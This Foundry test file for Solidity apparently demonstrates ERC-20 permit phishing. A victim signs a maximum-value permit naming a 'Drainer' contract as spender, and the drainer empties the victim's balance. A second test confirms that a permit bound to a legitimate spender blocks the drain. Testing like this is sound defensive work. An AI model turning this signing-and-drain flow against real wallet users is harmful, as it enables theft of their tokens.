// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console2.sol";
import "../src/PermitToken.sol";
import "../src/Drainer.sol";

contract PermitTest is Test {
    PermitToken token; Drainer drainer;
    uint256 victimKey = 0xA11CE; address victim;

    function setUp() public {
        token = new PermitToken();
        drainer = new Drainer(address(token));
        victim = vm.addr(victimKey);
        token.mint(victim, 100_000e18);
    }

    function _signPermit(address spender,uint value,uint deadline)
        internal returns(uint8 v,bytes32 r,bytes32 s)
    {
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01",token.DOMAIN_SEPARATOR(),
            keccak256(abi.encode(token.PERMIT_TYPEHASH(),victim,spender,value,token.nonces(victim),deadline))));
        (v,r,s) = vm.sign(victimKey,digest);
    }

    function testPermitPhish() public {
        // victim blindly signs a "gasless approval": spender is actually the drainer, value = max
        uint deadline = block.timestamp + 1 hours;
        (uint8 v,bytes32 r,bytes32 s) = _signPermit(address(drainer), type(uint).max, deadline);
        console2.log("Victim before (USDC):", token.balanceOf(victim)/1e18);
        drainer.drain(victim, deadline, v, r, s);
        console2.log("Victim after  (USDC):", token.balanceOf(victim)/1e18);
        console2.log("Drainer holds (USDC):", token.balanceOf(address(drainer))/1e18);
        assertEq(token.balanceOf(victim), 0);
        assertEq(token.balanceOf(address(drainer)), 100_000e18);
    }

    function testSpenderBound() public {
        // a permit bound to a LEGIT spender: the drainer cannot pull
        address legit = address(0xBEEF);
        uint deadline = block.timestamp + 1 hours;
        (uint8 v,bytes32 r,bytes32 s) = _signPermit(legit, 1000e18, deadline);
        token.permit(victim, legit, 1000e18, deadline, v, r, s);
        vm.prank(address(drainer));
        vm.expectRevert();
        token.transferFrom(victim, address(drainer), 1000e18); // allowance only for legit
    }
}
